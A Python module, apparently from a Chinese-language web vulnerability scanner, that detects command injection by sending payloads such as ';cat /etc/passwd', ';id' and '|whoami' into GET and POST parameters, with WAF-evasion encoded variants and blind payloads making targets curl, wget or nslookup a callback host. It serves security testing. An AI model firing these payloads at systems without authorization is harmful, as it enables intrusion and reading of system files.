"""命令注入检测POC"""

import re
from typing import Optional

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_HIGH


class CMDiPOC(BasePOC):
    tags = ["cmdi", "rce"]
    name = "命令注入"
    severity = SEVERITY_HIGH
    category = "注入漏洞"

    # 传统回退模式使用的默认参数名
    GET_PARAMS = [
        "cmd", "exec", "command", "ping", "ip", "host", "target",
        "domain", "query", "url", "path", "file", "dir", "name",
        "args", "param", "input", "data", "callback",
    ]

    # 平台无关的检测payload与对应特征
    PAYLOADS = [
        (";cat /etc/passwd", [r"root:.*?:0:0:"], "Linux命令注入(cat)"),
        ("|cat /etc/passwd", [r"root:.*?:0:0:"], "Linux命令注入(pipe cat)"),
        ("&&cat /etc/passwd", [r"root:.*?:0:0:"], "Linux命令注入(&& cat)"),
        ("`cat /etc/passwd`", [r"root:.*?:0:0:"], "Linux命令注入(反引号)"),
        ("$(cat /etc/passwd)", [r"root:.*?:0:0:"], "Linux命令注入($())"),
        (";id", [r"uid=\d+\(\w+\)\s+gid=\d+"], "Linux命令注入(id)"),
        ("|id", [r"uid=\d+\(\w+\)\s+gid=\d+"], "Linux命令注入(pipe id)"),
        ("&&id", [r"uid=\d+\(\w+\)\s+gid=\d+"], "Linux命令注入(&& id)"),
        ("&dir", [r"Volume\s+in\s+drive\s+|Directory\s+of\s+|^\s*\d{1,2}/\d{1,2}/\d{2,4}"], "Windows命令注入(dir)"),
        ("|dir", [r"Volume\s+in\s+drive\s+|Directory\s+of\s+|^\s*\d{1,2}/\d{1,2}/\d{2,4}"], "Windows命令注入(pipe dir)"),
        ("&whoami", [r"nt authority|^[a-zA-Z0-9_-]+\\\\[a-zA-Z0-9_-]+$"], "Windows命令注入(whoami)"),
        ("|whoami", [r"nt authority|^[a-zA-Z0-9_-]+\\\\[a-zA-Z0-9_-]+$"], "Windows命令注入(pipe whoami)"),
        ("&ipconfig", [r"Windows\s+IP\s+Configuration|IPv4\s+Address|Subnet\s+Mask"], "Windows命令注入(ipconfig)"),
        ("|ipconfig", [r"Windows\s+IP\s+Configuration|IPv4\s+Address|Subnet\s+Mask"], "Windows命令注入(pipe ipconfig)"),
    ]

    # OOB 盲检测payload模板
    OOB_PAYLOADS = [
        (";curl {oob_url}", "curl OOB"),
        ("|curl {oob_url}", "pipe curl OOB"),
        ("&&curl {oob_url}", "&& curl OOB"),
        (";wget -qO- {oob_url}", "wget OOB"),
        ("|wget -qO- {oob_url}", "pipe wget OOB"),
        (";nslookup {oob_domain}", "nslookup OOB"),
        ("|nslookup {oob_domain}", "pipe nslookup OOB"),
        (";ping -c 1 {oob_domain}", "ping OOB"),
        ("|ping -c 1 {oob_domain}", "pipe ping OOB"),
        ("&curl {oob_url}", "win curl OOB"),
        ("&nslookup {oob_domain}", "win nslookup OOB"),
    ]

    async def check(self) -> Optional[bool]:
        # 优先使用插入点自动发现
        points = await self.discover_insertion_points()
        if points:
            return await self._check_with_points(points)
        # 回退到传统硬编码参数模式
        return await self._check_legacy()

    # ------------------------------------------------------------------ #
    # 插入点驱动检测（新方式）
    # ------------------------------------------------------------------ #

    async def _check_with_points(self, points) -> Optional[bool]:
        # WAF 检测 → 生成 Ghost Bits 编码变体
        _ghost_payloads = []
        if self.http.waf_detected:
            for payload, patterns, desc in self.PAYLOADS:
                try:
                    for variant in self.encode_payload(payload):
                        _ghost_payloads.append((variant, patterns, f"Ghost Bits {desc}"))
                except Exception:
                    pass
        all_payloads = list(self.PAYLOADS) + _ghost_payloads

        for point in points:
            # path/fragment/cmdi意义不大，跳过
            if point.location in ("path", "fragment"):
                continue

            base_url, base_kwargs = point.inject("test")
            base_resp = await self.http.request(
                point.method, base_url, use_cache=False, **base_kwargs,
            )
            if not base_resp:
                continue
            base_text = base_resp.get("text", "")

            for payload, patterns, desc in all_payloads:
                new_url, kwargs = point.inject(payload)
                resp = await self.http.request(
                    point.method, new_url, use_cache=False, **kwargs,
                )
                if not resp:
                    continue
                text = resp.get("text", "")
                if text == base_text:
                    continue
                for pat in patterns:
                    if re.search(pat, text, re.MULTILINE | re.IGNORECASE):
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描",
                            name=self.name,
                            severity=self.severity,
                            target=new_url,
                            detail=f"参数 {point.name} ({point.location}) 可能存在命令注入 ({desc})",
                            evidence=f"Payload: {payload}\n响应匹配特征: {pat}",
                            solution="禁止用户输入直接拼接到系统命令中，使用参数化API或白名单校验；启用WAF规则",
                            request_raw=resp.get("request_raw", ""),
                            response_raw=resp.get("response_raw", ""),
                        ))
                        return True

        # OOB 盲检测
        if self.http.oob:
            return await self._check_oob_with_points(points)
        return None

    async def _check_oob_with_points(self, points) -> Optional[bool]:
        oob = self.http.oob
        token = oob.generate_token(prefix="cmdi")
        await oob.register(token, ttl=120)
        oob_url = oob.get_http_url(token)
        oob_domain = oob.get_dns_domain(token)
        self.logger.log(f"[CMDi] OOB 盲检测: token={token}")

        for point in points:
            if point.location in ("path", "fragment"):
                continue
            for template, desc in self.OOB_PAYLOADS:
                payload = template.format(oob_url=oob_url, oob_domain=oob_domain)
                try:
                    new_url, kwargs = point.inject(payload)
                    await self.http.request(
                        point.method, new_url, **kwargs,
                    )
                except Exception:
                    pass

        self.logger.log("[CMDi] 等待 OOB 回调 (最多30s)...")
        entry = await oob.poll(token, timeout=30, interval=2)

        if entry and entry.hit_count > 0:
            records = entry.records
            sources = ", ".join(set(r.source_ip for r in records))
            protocols = ", ".join(set(r.protocol for r in records))
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=f"{self.name}(OOB盲检测)",
                severity=self.severity,
                target=self.target.url,
                detail="目标存在盲命令注入漏洞（OOB 反连确认）",
                evidence=(
                    f"OOB 收到来自 {sources} 的回调（协议: {protocols}），"
                    f"命中 {entry.hit_count} 次。Token: {token}\n"
                    f"说明目标执行了用户输入中的系统命令并发起外部网络请求。"
                ),
                solution=(
                    "禁止用户输入直接拼接到系统命令中，使用参数化API或白名单校验；"
                    "启用WAF规则；使用沙箱或容器隔离命令执行环境"
                ),
            ))
            return True
        else:
            self.logger.log("[CMDi] OOB 未收到回调（盲命令注入未触发）")
            return None

    # ------------------------------------------------------------------ #
    # 传统硬编码参数检测（回退兼容）
    # ------------------------------------------------------------------ #

    async def _check_legacy(self) -> Optional[bool]:
        # WAF 检测 → 生成 Ghost Bits 编码变体
        _ghost_payloads = []
        if self.http.waf_detected:
            for payload, patterns, desc in self.PAYLOADS:
                try:
                    for variant in self.encode_payload(payload):
                        _ghost_payloads.append((variant, patterns, f"Ghost Bits {desc}"))
                except Exception:
                    pass
        all_payloads = list(self.PAYLOADS) + _ghost_payloads

        params_to_test = self.get_params(self.GET_PARAMS)

        # GET参数测试
        for param in params_to_test:
            base_url = f"{self.target.url}?{param}=test"
            base_resp = await self.http.get(base_url)
            if not base_resp:
                continue
            base_text = base_resp.get("text", "")

            for payload, patterns, desc in all_payloads:
                test_url = f"{self.target.url}?{param}={payload}"
                resp = await self.http.get(test_url)
                if not resp:
                    continue
                text = resp.get("text", "")
                if text == base_text:
                    continue
                for pat in patterns:
                    if re.search(pat, text, re.MULTILINE | re.IGNORECASE):
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描",
                            name=self.name,
                            severity=self.severity,
                            target=test_url,
                            detail=f"参数 {param} 可能存在命令注入 ({desc})",
                            evidence=f"Payload: {payload}\n响应匹配特征: {pat}",
                            solution="禁止用户输入直接拼接到系统命令中，使用参数化API或白名单校验；启用WAF规则",
                            request_raw=resp.get("request_raw", ""),
                            response_raw=resp.get("response_raw", ""),
                        ))
                        return True

        # POST body测试（简单表单）
        for param in params_to_test:
            base_resp = await self.http.post(
                self.target.url, data={param: "test"},
            )
            if not base_resp:
                continue
            base_text = base_resp.get("text", "")

            for payload, patterns, desc in all_payloads:
                resp = await self.http.post(
                    self.target.url, data={param: payload},
                )
                if not resp:
                    continue
                text = resp.get("text", "")
                if text == base_text:
                    continue
                for pat in patterns:
                    if re.search(pat, text, re.MULTILINE | re.IGNORECASE):
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描",
                            name=f"{self.name}(POST)",
                            severity=self.severity,
                            target=self.target.url,
                            detail=f"POST参数 {param} 可能存在命令注入 ({desc})",
                            evidence=f"Payload: {payload}\n响应匹配特征: {pat}",
                            solution="禁止用户输入直接拼接到系统命令中，使用参数化API或白名单校验；启用WAF规则",
                            request_raw=resp.get("request_raw", ""),
                            response_raw=resp.get("response_raw", ""),
                        ))
                        return True

        # 错误信息泄露检测
        error_payloads = [
            "; invalid_command_xyz",
            "| invalid_command_xyz",
            "& invalid_command_xyz",
        ]
        error_keywords = [
            "command not found", "not recognized", "syntax error",
            "is not a valid", "unknown command", "错误的命令",
            "sh:", "bash:", "cmd.exe",
        ]
        for param in params_to_test[:5]:
            for payload in error_payloads:
                test_url = f"{self.target.url}?{param}={payload}"
                resp = await self.http.get(test_url)
                if not resp:
                    continue
                text = resp.get("text", "").lower()
                for kw in error_keywords:
                    if kw in text and kw not in base_text.lower():
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描", name=self.name, severity=self.severity,
                            target=test_url,
                            detail=f"参数 {param} 可能存在命令注入 (错误信息泄露)",
                            evidence=f"Payload: {payload}\n响应包含命令错误信息: {kw}",
                            solution="禁止将用户输入拼接到系统命令；配置自定义错误处理"
                        ))
                        return True

        # OOB 盲命令注入检测
        if self.http.oob:
            return await self._check_oob_legacy(params_to_test)
        return None

    async def _check_oob_legacy(self, params_to_test) -> Optional[bool]:
        oob = self.http.oob
        token = oob.generate_token(prefix="cmdi")
        await oob.register(token, ttl=120)
        oob_url = oob.get_http_url(token)
        oob_domain = oob.get_dns_domain(token)
        self.logger.log(f"[CMDi] OOB 盲检测: token={token}")

        # GET 参数测试
        for param in params_to_test:
            for template, _desc in self.OOB_PAYLOADS:
                payload = template.format(oob_url=oob_url, oob_domain=oob_domain)
                try:
                    await self.http.get(
                        f"{self.target.url}?{param}={payload}",
                    )
                except Exception:
                    pass

        # POST 参数测试
        for param in params_to_test:
            for template, _desc in self.OOB_PAYLOADS:
                payload = template.format(oob_url=oob_url, oob_domain=oob_domain)
                try:
                    await self.http.post(
                        self.target.url, data={param: payload},
                    )
                except Exception:
                    pass

        self.logger.log("[CMDi] 等待 OOB 回调 (最多30s)...")
        entry = await oob.poll(token, timeout=30, interval=2)

        if entry and entry.hit_count > 0:
            records = entry.records
            sources = ", ".join(set(r.source_ip for r in records))
            protocols = ", ".join(set(r.protocol for r in records))
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=f"{self.name}(OOB盲检测)",
                severity=self.severity,
                target=self.target.url,
                detail="目标存在盲命令注入漏洞（OOB 反连确认）",
                evidence=(
                    f"OOB 收到来自 {sources} 的回调（协议: {protocols}），"
                    f"命中 {entry.hit_count} 次。Token: {token}\n"
                    f"说明目标执行了用户输入中的系统命令并发起外部网络请求。"
                ),
                solution=(
                    "禁止用户输入直接拼接到系统命令中，使用参数化API或白名单校验；"
                    "启用WAF规则；使用沙箱或容器隔离命令执行环境"
                ),
            ))
            return True
        else:
            self.logger.log("[CMDi] OOB 未收到回调（盲命令注入未触发）")
            return None
